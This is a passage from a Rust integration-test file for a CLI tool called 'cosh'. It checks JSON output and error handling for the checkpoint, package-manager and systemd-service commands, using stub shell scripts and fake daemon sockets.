        if case == "string_length" {
            // InitOk with a string that fits the frame but never arrives.
            stream.write_all(&0_u32.to_le_bytes()).unwrap();
            stream
                .write_all(&u64::from(RESPONSE_LEN - 12).to_le_bytes())
                .unwrap();
        }
        let daemon = thread::spawn(move || {
            // Keep the client blocked so transient preallocation is observable.
            thread::sleep(Duration::from_millis(200));
            if case == "zero_payload" {
                let chunk = [0; 64 * 1024];
                for _ in 0..RESPONSE_LEN as usize / chunk.len() {
                    stream.write_all(&chunk).unwrap();
                }
            }
        });
        let mut peak = baseline;
        let exit = loop {
            if let Some(size) = vm_size_kib(child.0.id()) {
                peak = peak.max(size);
            }
            if let Some(status) = child.0.try_wait().unwrap() {
                break status;
            }
            assert!(Instant::now() < deadline, "{case}: CLI timed out");
            thread::sleep(Duration::from_millis(1));
        };
        daemon.join().unwrap();
        let mut stdout = String::new();
        child
            .0
            .stdout
            .take()
            .unwrap()
            .read_to_string(&mut stdout)
            .unwrap();
        let response: serde_json::Value = serde_json::from_str(&stdout).unwrap();
        assert_eq!(exit.code(), Some(1), "{case}");
        assert_eq!(response["error"]["code"], "CheckpointProtocolError");
        let expected_kind = if case == "zero_payload" {
            "unexpected_response"
        } else {
            "truncated_payload"
        };
        assert_eq!(response["error"]["details"]["kind"], expected_kind);
        eprintln!("{case}: VmSize growth {} KiB", peak - baseline);
        assert!(
            peak - baseline < 4 * 1024,
            "{case}: VmSize grew by {} KiB (baseline {baseline}, peak {peak})",
            peak - baseline,
        );
        let directory_path = directory.path().to_owned();
        drop(directory);
        assert!(!directory_path.exists(), "{case}: temporary files remain");
    }
}

#[test]
fn test_checkpoint_create_skipped_is_success() {
    let reason = "workspace has no changes";
    let (_dir, socket_path, daemon) = spawn_checkpoint_skipped_daemon(reason);
    let output = cosh_bin()
        .args([
            "checkpoint",
            "create",
            "--workspace",
            "/tmp",
            "--id",
            "snap-001",
            "--socket",
            &socket_path,
        ])
        .output()
        .unwrap();
    daemon.join().unwrap();

    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], true);
    assert!(json["error"].is_null());
    assert_eq!(json["data"]["snapshot_id"], serde_json::Value::Null);
    assert_eq!(json["data"]["workspace"], "/tmp");
    assert_eq!(json["data"]["skipped"], true);
    assert_eq!(json["data"]["reason"], reason);
    assert_eq!(json["meta"]["subsystem"], "checkpoint");
    assert_eq!(json["meta"]["dry_run"], false);
}

#[test]
fn test_checkpoint_create_does_not_expose_pin() {
    let output = cosh_bin()
        .args(["checkpoint", "create", "--help"])
        .output()
        .unwrap();
    assert!(output.status.success());
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(
        !stdout.contains("--pin"),
        "help still lists --pin: {stdout}"
    );

    let rejected = cosh_bin()
        .args([
            "checkpoint",
            "create",
            "--workspace",
            "/tmp",
            "--id",
            "snap-001",
            "--pin",
        ])
        .output()
        .unwrap();
    assert_eq!(rejected.status.code(), Some(2));
    let stderr = String::from_utf8_lossy(&rejected.stderr);
    assert!(
        stderr.contains("--pin"),
        "unexpected rejection message: {stderr}"
    );
}

#[test]
fn test_checkpoint_create_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "create",
            "--workspace",
            "/tmp",
            "--id",
            "snap-001",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    // Should exit with code 1
    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();

    // Verify error envelope
    assert_eq!(json["ok"], false);
    assert!(json["data"].is_null());
    assert!(json["error"].is_object());

    let error = &json["error"];
    assert_eq!(error["subsystem"], "checkpoint");
    assert!(error["message"].as_str().unwrap().contains("ws-ckpt"));
    assert!(error["hint"].is_string());
    assert_eq!(error["recoverable"], true);

    // Verify meta still present on errors
    let meta = &json["meta"];
    assert_eq!(meta["subsystem"], "checkpoint");
}

#[test]
fn test_checkpoint_list_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "list",
            "--workspace",
            "/tmp",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

#[test]
fn test_checkpoint_delete_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "delete",
            "--snapshot",
            "snap-001",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

#[test]
fn test_checkpoint_init_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "init",
            "--workspace",
            "/tmp",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

#[test]
fn test_checkpoint_diff_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "diff",
            "--workspace",
            "/tmp",
            "--from",
            "snap-001",
            "--to",
            "snap-002",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

#[test]
fn test_checkpoint_status_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "status",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert!(json["error"]["message"]
        .as_str()
        .unwrap()
        .contains("ws-ckpt"));
}

#[test]
fn test_checkpoint_restore_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "restore",
            "snap-001",
            "--workspace",
            "/tmp",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

#[test]
fn test_checkpoint_recover_warning_uses_meta_and_preserves_success_data() {
    for warning in [None, Some("Backup retained at /tmp/ws.pre-init-bak")] {
        // RecoverOk retains wire index 12; RecoverWithWarning was appended at 26.
        let variant: u32 = if warning.is_some() { 26 } else { 12 };
        let workspace = "/tmp/ws";
        let mut payload = variant.to_le_bytes().to_vec();
        for value in std::iter::once(workspace).chain(warning) {
            payload.extend_from_slice(&(value.len() as u64).to_le_bytes());
            payload.extend_from_slice(value.as_bytes());
        }
        let (_directory, socket, daemon) = spawn_checkpoint_response_daemon(payload);
        let output = cosh_bin()
            .args([
                "checkpoint",
                "recover",
                "--workspace",
                workspace,
                "--socket",
                &socket,
            ])
            .output()
            .unwrap();
        daemon.join().unwrap();
        assert_eq!(output.status.code(), Some(0), "{output:?}");
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
        assert_eq!(json["ok"], true);
        assert_eq!(json["data"], serde_json::json!({"workspace": workspace}));
        assert_eq!(json["meta"]["subsystem"], "checkpoint");
        match warning {
            Some(warning) => assert_eq!(json["meta"]["warning"], warning),
            None => assert!(json["meta"].get("warning").is_none()),
        }
        assert!(json.get("error").is_none());
    }
}

#[test]
fn test_checkpoint_recover_missing_workspace_reaches_daemon() {
    let dir = tempfile::tempdir().unwrap();
    let output = cosh_bin()
        .args([
            "checkpoint",
            "recover",
            "--workspace",
            dir.path().join("missing-workspace").to_str().unwrap(),
            "--socket",
            dir.path().join("missing.sock").to_str().unwrap(),
        ])
        .output()
        .expect("failed to execute cosh-cli");
    assert_eq!(output.status.code(), Some(1));
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

#[test]
fn test_checkpoint_recover_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "recover",
            "--workspace",
            "/tmp",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

#[test]
fn test_checkpoint_cleanup_daemon_unavailable() {
    let output = cosh_bin()
        .args([
            "checkpoint",
            "cleanup",
            "--workspace",
            "/tmp",
            "--socket",
            "/tmp/nonexistent-ws-ckpt.sock",
        ])
        .output()
        .unwrap();

    assert_eq!(output.status.code(), Some(1));

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "CheckpointDaemonUnavailable");
}

// --- pkg search: installed field accuracy ---

#[test]
fn test_pkg_search_bash_matches_installed_package_list() {
    let output = cosh_bin().args(["pkg", "search", "bash"]).output().unwrap();

    assert!(output.status.success());

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();

    assert_eq!(json["ok"], true);
    let packages = json["data"]["packages"].as_array().unwrap();

    let bash_entry = packages
        .iter()
        .find(|package| package["name"] == "bash")
        .expect("Expected 'bash' in search results");

    let installed_output = cosh_bin()
        .args(["pkg", "list", "--installed"])
        .output()
        .unwrap();
    assert!(installed_output.status.success());
    let installed: serde_json::Value =
        serde_json::from_slice(&installed_output.stdout).expect("installed package JSON");
    let bash_is_managed = installed["data"]["packages"]
        .as_array()
        .expect("installed package array")
        .iter()
        .any(|package| package["name"] == "bash");

    assert_eq!(
        bash_entry["installed"].as_bool(),
        Some(bash_is_managed),
        "search installation state must match the active package manager"
    );
}

#[test]
fn test_apt_pkg_search_glob_returns_only_matching_names() {
    if pkg_manager_available().0 != "apt" {
        return;
    }

    let output = cosh_bin().args(["pkg", "search", "lib*"]).output().unwrap();
    assert!(output.status.success());

    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let packages = json["data"]["packages"].as_array().unwrap();
    assert!(
        !packages.is_empty(),
        "apt-cache should find library packages"
    );
    assert!(packages.iter().all(|package| {
        package["name"]
            .as_str()
            .is_some_and(|name| name.starts_with("lib"))
    }));
}

// --- pkg list: JSON envelope ---

fn pkg_list_with_backend_fixture(
    stdout: &str,
    stderr: &str,
    exit_code: u8,
    installed: bool,
) -> Output {
    use std::os::unix::fs::PermissionsExt;

    let directory = tempfile::tempdir().unwrap();
    for program in ["brew", "dnf", "dpkg-query", "zypper"] {
        let path = directory.path().join(program);
        std::fs::write(
            &path,
            "#!/bin/sh\n\
             printf '%s' \"$COSH_TEST_PKG_STDOUT\"\n\
             printf '%s' \"$COSH_TEST_PKG_STDERR\" >&2\n\
             exit \"$COSH_TEST_PKG_EXIT\"\n",
        )
        .unwrap();
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
    }
    let version = directory.path().join("sw_vers");
    std::fs::write(&version, "#!/bin/sh\nprintf '15.0\\n'\n").unwrap();
    std::fs::set_permissions(version, std::fs::Permissions::from_mode(0o755)).unwrap();

    let mut command = cosh_bin();
    command
        .args(["pkg", "list"])
        .env("HOME", directory.path())
        .env("PATH", directory.path())
        .env("COSH_TEST_PKG_STDOUT", stdout)
        .env("COSH_TEST_PKG_STDERR", stderr)
        .env("COSH_TEST_PKG_EXIT", exit_code.to_string());
    if installed {
        command.arg("--installed");
    }
    command.output().unwrap()
}

fn pkg_list_fixture_row() -> &'static str {
    use cosh_platform::detect::{Distro, PkgManager};

    match Distro::detect().pkg_manager() {
        PkgManager::Dnf => "Installed Packages\ndemo.x86_64 1.2.3 @fixture\n",
        PkgManager::Apt => "demo\t1.2.3\tii \n",
        PkgManager::Zypper => {
            "S | Name | Type | Version | Arch | Repository\n\
             --+------+------+---------+------+-----------\n\
             i | demo | package | 1.2.3 | x86_64 | fixture\n"
        }
        PkgManager::Brew => "demo 1.2.3\n",
        PkgManager::Unknown => panic!("package-list fixtures require a supported distro"),
    }
}

#[test]
fn test_pkg_list_fixture_reports_backend_failure() {
    for installed in [false, true] {
        for stdout in ["", pkg_list_fixture_row()] {
            let output = pkg_list_with_backend_fixture(
                stdout,
                "fixture package database unavailable",
                2,
                installed,
            );
            let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
            assert_eq!(output.status.code(), Some(1), "{json}");
            assert_eq!(json["ok"], false);
            assert_eq!(json["error"]["code"], "PkgBackendError");
            assert_eq!(json["error"]["subsystem"], "pkg");
            assert!(json["error"]["message"]
                .as_str()
                .unwrap()
                .contains("fixture package database unavailable"));
            assert!(json.get("data").is_none());
            assert_eq!(json["meta"]["subsystem"], "pkg");
        }
    }
}

#[test]
fn test_pkg_list_fixture_reports_exit_status_without_diagnostic() {
    for stderr in ["", " \t\n"] {
        let output = pkg_list_with_backend_fixture("", stderr, 42, true);
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
        assert_eq!(output.status.code(), Some(1), "{json}");
        assert_eq!(json["ok"], false);
        assert_eq!(json["error"]["code"], "PkgBackendError");
        assert!(json["error"]["message"].as_str().unwrap().contains("42"));
        assert!(json.get("data").is_none());
    }
}

#[test]
fn test_pkg_list_fixture_preserves_successful_inventories() {
    for installed in [false, true] {
        for stdout in ["", pkg_list_fixture_row()] {
            let output = pkg_list_with_backend_fixture(stdout, "fixture warning", 0, installed);
            let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
            assert_eq!(output.status.code(), Some(0), "{json}");
            assert_eq!(json["ok"], true);
            let expected_total = usize::from(!stdout.is_empty());
            assert_eq!(json["data"]["total"], expected_total);
            let packages = json["data"]["packages"].as_array().unwrap();
            assert_eq!(packages.len(), expected_total);
            if expected_total != 0 {
                assert_eq!(packages[0]["name"], "demo");
                assert_eq!(packages[0]["version"], "1.2.3");
            }
        }
    }
}

#[test]
fn test_pkg_list_json_envelope() {
    let output = cosh_bin()
        .args(["pkg", "list", "--installed"])
        .output()
        .unwrap();

    assert!(output.status.success());

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();

    assert_eq!(json["ok"], true);
    assert!(json["data"]["packages"].is_array());
    assert!(json["data"]["total"].is_u64());
    assert_eq!(json["meta"]["subsystem"], "pkg");
}

// --- pkg install: dry-run ---

#[test]
fn test_pkg_install_dry_run_json_envelope() {
    let (_, available) = pkg_manager_available();
    if !available {
        eprintln!("skipping: no working package manager found");
        return;
    }
    // dry-run now validates package existence; use "bash" which is universally available.
    let output = cosh_bin()
        .args(["pkg", "install", "--dry-run", "bash"])
        .output()
        .unwrap();

    assert!(
        output.status.success(),
        "dry-run install of 'bash' should succeed: stdout={}, stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();

    assert_eq!(json["ok"], true);
    assert_eq!(json["data"]["package"], "bash");
    assert_eq!(json["meta"]["subsystem"], "pkg");
    assert_eq!(json["meta"]["dry_run"], true);
}

#[test]
fn test_pkg_install_dry_run_nonexistent_fails() {
    let (_, available) = pkg_manager_available();
    if !available {
        eprintln!("skipping: no working package manager found");
        return;
    }
    let output = cosh_bin()
        .args(["pkg", "install", "--dry-run", "no-such-pkg-xyz-12345"])
        .output()
        .unwrap();

    assert!(
        !output.status.success(),
        "dry-run install of a nonexistent package should fail"
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();

    assert_eq!(json["ok"], false);
    assert!(
        json["error"]["message"]
            .as_str()
            .unwrap_or("")
            .contains("not found"),
        "error message should mention 'not found': {}",
        json["error"]["message"]
    );
    assert_eq!(json["meta"]["subsystem"], "pkg");
    assert_eq!(json["meta"]["dry_run"], true);
}

#[test]
fn test_pkg_remove_dry_run_json_envelope() {
    let (_, available) = pkg_manager_available();
    if !available {
        eprintln!("skipping: no working package manager found");
        return;
    }
    let Some(package) = installed_package_sample() else {
        eprintln!("skipping: package manager returned no installed package sample");
        return;
    };
    let output = cosh_bin()
        .args(["pkg", "remove", "--dry-run", &package])
        .output()
        .unwrap();

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();

    assert_eq!(json["ok"].as_bool(), Some(output.status.success()));
    assert_eq!(json["meta"]["dry_run"], true);
    assert_eq!(json["meta"]["subsystem"], "pkg");
    if output.status.success() {
        assert_eq!(json["data"]["package"], package);
    } else {
        assert!(json["error"]["code"].is_string(), "{json}");
        assert!(json["error"]["message"].is_string(), "{json}");
    }
}

#[test]
fn test_pkg_remove_dry_run_nonexistent_fails() {
    let (_, available) = pkg_manager_available();
    if !available {
        eprintln!("skipping: no working package manager found");
        return;
    }
    let output = cosh_bin()
        .args(["pkg", "remove", "--dry-run", "no-such-pkg-xyz-12345"])
        .output()
        .unwrap();

    assert!(
        !output.status.success(),
        "dry-run remove of a nonexistent package should fail"
    );

    let stdout = String::from_utf8_lossy(&output.stdout);
    let json: serde_json::Value = serde_json::from_str(&stdout).unwrap();

    assert_eq!(json["ok"], false);
    assert_eq!(json["meta"]["subsystem"], "pkg");
    assert_eq!(json["meta"]["dry_run"], true);
}

// --- svc: integration tests ---

fn svc_list_with_systemctl_fixture(
    stdout: &str,
    stderr: &str,
    exit_code: u8,
    state: Option<&str>,
    plain_stdout: Option<&str>,
) -> (Output, Option<String>) {
    svc_list_with_systemctl_fixture_split(stdout, stderr, exit_code, "", "", 0, state, plain_stdout)
}

fn svc_list_with_systemctl_fixture_and_unit_files(
    units_stdout: &str,
    unit_files_stdout: &str,
    stderr: &str,
    exit_code: u8,
    state: Option<&str>,
) -> (Output, Option<String>) {
    svc_list_with_systemctl_fixture_split(
        units_stdout,
        stderr,
        exit_code,
        unit_files_stdout,
        "",
        0,
        state,
        None,
    )
}

fn svc_list_with_systemctl_fixture_split(
    units_stdout: &str,
    units_stderr: &str,
    units_exit_code: u8,
    unit_files_stdout: &str,
    unit_files_stderr: &str,
    unit_files_exit_code: u8,
    state: Option<&str>,
    plain_stdout: Option<&str>,
) -> (Output, Option<String>) {
    use std::os::unix::fs::PermissionsExt;

    let directory = tempfile::tempdir().unwrap();
    let systemctl = directory.path().join("systemctl");
    let arguments = directory.path().join("systemctl-args");
    std::fs::write(
        &systemctl,
        "#!/bin/sh\n\
         if [ \"$1\" = \"list-unit-files\" ]; then\n\
           printf '%s' \"$COSH_TEST_SYSTEMCTL_UNIT_FILES_STDOUT\"\n\
           printf '%s' \"$COSH_TEST_SYSTEMCTL_UNIT_FILES_STDERR\" >&2\n\
           exit \"$COSH_TEST_SYSTEMCTL_UNIT_FILES_EXIT\"\n\
         fi\n\
         printf '%s\\n' \"$@\" > \"$COSH_TEST_SYSTEMCTL_ARGS\"\n\
         stdout=$COSH_TEST_SYSTEMCTL_STDOUT\n\
         for argument in \"$@\"; do\n\
           if [ \"$argument\" = --plain ]; then\n\
             stdout=$COSH_TEST_SYSTEMCTL_PLAIN_STDOUT\n\
           fi\n\
         done\n\
         printf '%s' \"$stdout\"\n\
         printf '%s' \"$COSH_TEST_SYSTEMCTL_STDERR\" >&2\n\
         exit \"$COSH_TEST_SYSTEMCTL_EXIT\"\n",
    )
    .unwrap();
    std::fs::set_permissions(&systemctl, std::fs::Permissions::from_mode(0o755)).unwrap();

    let mut command = cosh_bin();
    command
        .args(["svc", "list"])
        .env("HOME", directory.path())
        .env("PATH", directory.path())
        .env("COSH_TEST_SYSTEMCTL_ARGS", &arguments)
        .env("COSH_TEST_SYSTEMCTL_STDOUT", units_stdout)
        .env(
            "COSH_TEST_SYSTEMCTL_PLAIN_STDOUT",
            plain_stdout.unwrap_or(units_stdout),
        )
        .env("COSH_TEST_SYSTEMCTL_STDERR", units_stderr)
        .env("COSH_TEST_SYSTEMCTL_EXIT", units_exit_code.to_string())
        .env("COSH_TEST_SYSTEMCTL_UNIT_FILES_STDOUT", unit_files_stdout)
        .env("COSH_TEST_SYSTEMCTL_UNIT_FILES_STDERR", unit_files_stderr)
        .env(
            "COSH_TEST_SYSTEMCTL_UNIT_FILES_EXIT",
            unit_files_exit_code.to_string(),
        );
    if let Some(state) = state {
        command.args(["--state", state]);
    }
    let output = command.output().unwrap();
    let recorded_arguments = match std::fs::read_to_string(arguments) {
        Ok(arguments) => Some(arguments),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => None,
        Err(error) => panic!("could not read systemctl fixture arguments: {error}"),
    };
    (output, recorded_arguments)
}

#[test]
fn test_svc_list_fixture_reports_command_failure() {
    let diagnostic = "Failed to connect to bus: fixture unavailable";
    for stdout in ["", "demo.service loaded active running Fixture Service\n"] {
        let (output, arguments) =
            svc_list_with_systemctl_fixture(stdout, diagnostic, 7, None, None);
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

        assert_eq!(output.status.code(), Some(1), "stdout fixture: {stdout:?}");
        assert_eq!(json["ok"], false);
        assert_eq!(json["error"]["code"], "Unknown");
        assert_eq!(json["error"]["subsystem"], "svc");
        assert!(json["error"]["message"]
            .as_str()
            .unwrap()
            .contains(diagnostic));
        assert!(json.get("data").is_none());
        assert_eq!(json["meta"]["subsystem"], "svc");
        assert_eq!(
            arguments.as_deref(),
            Some("list-units\n--type=service\n--no-pager\n--no-legend\n--plain\n")
        );
    }
}

#[test]
fn test_svc_list_fixture_reports_failure_without_stderr() {
    for stderr in ["", " \t\n"] {
        let (output, arguments) = svc_list_with_systemctl_fixture("", stderr, 7, None, None);
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

        assert_eq!(output.status.code(), Some(1), "stderr fixture: {stderr:?}");
        assert_eq!(json["ok"], false);
        assert_eq!(json["error"]["code"], "Unknown");
        assert_eq!(json["error"]["subsystem"], "svc");
        let message = json["error"]["message"].as_str().unwrap();
        assert!(message.contains("systemctl"), "{message:?}");
        assert!(message.contains('7'), "{message:?}");
        assert!(json.get("data").is_none());
        assert!(arguments.is_some(), "the systemctl fixture was not invoked");
    }
}

#[test]
fn test_svc_list_fixture_preserves_success_and_state_filter() {
    let service_line = "demo.service loaded active running Fixture Service\n";
    let failed_service_line = "demo.service loaded failed failed Fixture Service\n";
    for (stdout, state, expected_total, expected_state) in [
        ("", None, 0, ""),
        (service_line, None, 1, "Running"),
        (service_line, Some("running"), 1, "Running"),
        (failed_service_line, Some("failed"), 1, "Failed"),
    ] {
        let (output, arguments) = svc_list_with_systemctl_fixture(stdout, "", 0, state, None);
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

        assert_eq!(output.status.code(), Some(0));
        assert_eq!(json["ok"], true);
        assert_eq!(json["data"]["total"], expected_total);
        let services = json["data"]["services"].as_array().unwrap();
        assert_eq!(services.len(), expected_total as usize);
        if expected_total != 0 {
            assert_eq!(services[0]["name"], "demo");
            assert_eq!(services[0]["state"], expected_state);
            assert_eq!(services[0]["description"], "Fixture Service");
        }
        let mut expected_arguments =
            "list-units\n--type=service\n--no-pager\n--no-legend\n--plain\n".to_string();
        if let Some(state) = state {
            expected_arguments.push_str(&format!("--state\n{state}\n"));
        }
        assert_eq!(arguments.as_deref(), Some(expected_arguments.as_str()));
    }

    let (output, arguments) = svc_list_with_systemctl_fixture("", "", 7, Some("bogus"), None);
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    assert_eq!(output.status.code(), Some(1));
    assert_eq!(json["ok"], false);
    assert_eq!(json["error"]["code"], "InvalidInput");
    assert!(
        arguments.is_none(),
        "invalid filters must not run systemctl"
    );
}

#[test]
fn test_svc_list_fixture_enriches_enabled_and_filters_enabled_state() {
    let units = "\
sshd.service loaded active running OpenSSH server daemon\n\
nginx.service loaded active running The nginx HTTP server\n";
    let unit_files = "\
sshd.service enabled enabled\n\
nginx.service disabled disabled\n\
chronyd.service enabled enabled\n\
getty@.service enabled enabled\n";

    let (all_out, _) =
        svc_list_with_systemctl_fixture_and_unit_files(units, unit_files, "", 0, None);
    assert_eq!(all_out.status.code(), Some(0));
    let all_json: serde_json::Value = serde_json::from_slice(&all_out.stdout).unwrap();
    let all_svcs = all_json["data"]["services"].as_array().unwrap();
    assert_eq!(all_svcs.len(), 2);
    assert_eq!(all_svcs[0]["name"], "sshd");
    assert_eq!(all_svcs[0]["enabled"], true);
    assert_eq!(all_svcs[1]["name"], "nginx");
    assert_eq!(all_svcs[1]["enabled"], false);

    let (enabled_out, args) =
        svc_list_with_systemctl_fixture_and_unit_files(units, unit_files, "", 0, Some("enabled"));
    assert_eq!(enabled_out.status.code(), Some(0));
    assert_eq!(
        args.as_deref(),
        Some("list-units\n--type=service\n--no-pager\n--no-legend\n--plain\n--all\n")
    );
    let enabled_json: serde_json::Value = serde_json::from_slice(&enabled_out.stdout).unwrap();
    assert_eq!(enabled_json["ok"], true);
    assert_eq!(enabled_json["data"]["total"], 2);
    let enabled_svcs = enabled_json["data"]["services"].as_array().unwrap();
    assert_eq!(enabled_svcs[0]["name"], "sshd");
    assert_eq!(enabled_svcs[0]["enabled"], true);
    assert_eq!(enabled_svcs[0]["active"], true);
    assert_eq!(enabled_svcs[1]["name"], "chronyd");
    assert_eq!(enabled_svcs[1]["enabled"], true);
    assert_eq!(enabled_svcs[1]["active"], false);
}

#[test]
fn test_svc_list_fixture_reports_unit_file_query_failure() {
    let units = "demo.service loaded active running Fixture Service\n";
    let diagnostic = "Failed to list unit files: fixture unavailable";
    for state in [None, Some("running"), Some("enabled")] {
        let (output, _) =
            svc_list_with_systemctl_fixture_split(units, "", 0, "", diagnostic, 7, state, None);
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

        assert_eq!(output.status.code(), Some(1), "state={state:?}: {json}");
        assert_eq!(json["ok"], false, "state={state:?}: {json}");
        assert_eq!(json["error"]["code"], "Unknown");
        assert_eq!(json["error"]["subsystem"], "svc");
        assert!(
            json["error"]["message"]
                .as_str()
                .unwrap()
                .contains(diagnostic),
            "expected unit-file diagnostic for state={state:?}: {json}"
        );
    }
}

#[test]
fn test_svc_list_fixture_strips_failed_unit_marker() {
    // systemctl prefixes failed units with a status marker even with --no-legend.
    for marker in ["●", "*"] {
        let stdout = format!(
            "demo.service loaded active running Fixture Service\n\
             {marker} w3-failed.service loaded failed failed Failing Fixture\n"
        );
        let (output, _) = svc_list_with_systemctl_fixture(&stdout, "", 0, Some("failed"), None);
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

        assert_eq!(output.status.code(), Some(0), "marker: {marker:?}");
        assert_eq!(json["data"]["total"], 2, "marker: {marker:?}");
        let services = json["data"]["services"].as_array().unwrap();
        assert_eq!(services[0]["name"], "demo");
        assert_eq!(services[1]["name"], "w3-failed", "marker: {marker:?}");
        assert_eq!(services[1]["state"], "Failed");
        assert_eq!(services[1]["description"], "Failing Fixture");
    }
}

#[test]
fn test_svc_list_fixture_preserves_decorated_unit_fields() {
    let cases = [
        (
            "● broken.service loaded failed failed Broken service\n",
            "broken.service loaded failed failed Broken service\n",
            None,
            vec![("broken", "Failed", "Broken service")],
        ),
        (
            "● masked.service masked inactive dead Masked service\n",
            "masked.service masked inactive dead Masked service\n",
            None,
            vec![("masked", "Stopped", "Masked service")],
        ),
        (
            "● one.service loaded failed failed First service\n\
             ● two.service loaded failed failed Second service\n",
            "one.service loaded failed failed First service\n\
             two.service loaded failed failed Second service\n",
            Some("failed"),
            vec![
                ("one", "Failed", "First service"),
                ("two", "Failed", "Second service"),
            ],
        ),
    ];
    for (stdout, plain_stdout, state, expected) in cases {
        let (output, arguments) =
            svc_list_with_systemctl_fixture(stdout, "", 0, state, Some(plain_stdout));
        let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();

        assert_eq!(output.status.code(), Some(0));
        assert_eq!(json["ok"], true);
        assert_eq!(json["data"]["total"], expected.len());
        let services = json["data"]["services"].as_array().unwrap();
        assert_eq!(services.len(), expected.len());
        for (service, (name, state, description)) in services.iter().zip(expected) {
            assert_eq!(service["name"], name, "stdout fixture: {stdout:?}");
            assert_eq!(service["state"], state);
            assert_eq!(service["active"], false);
            assert_eq!(service["description"], description);
        }
        assert!(arguments
            .unwrap()
            .lines()
            .any(|argument| argument == "--plain"));
    }
}

#[test]
fn test_svc_list_json_envelope() {
    if !systemctl_query_available() {
        eprintln!("skipping: systemctl service queries are unavailable");
        return;
    }

    let output = cosh_bin().args(["svc", "list"]).output().unwrap();

    assert!(output.status.success());

    let stdout = String::from_utf8_lossy(&output.stdout);
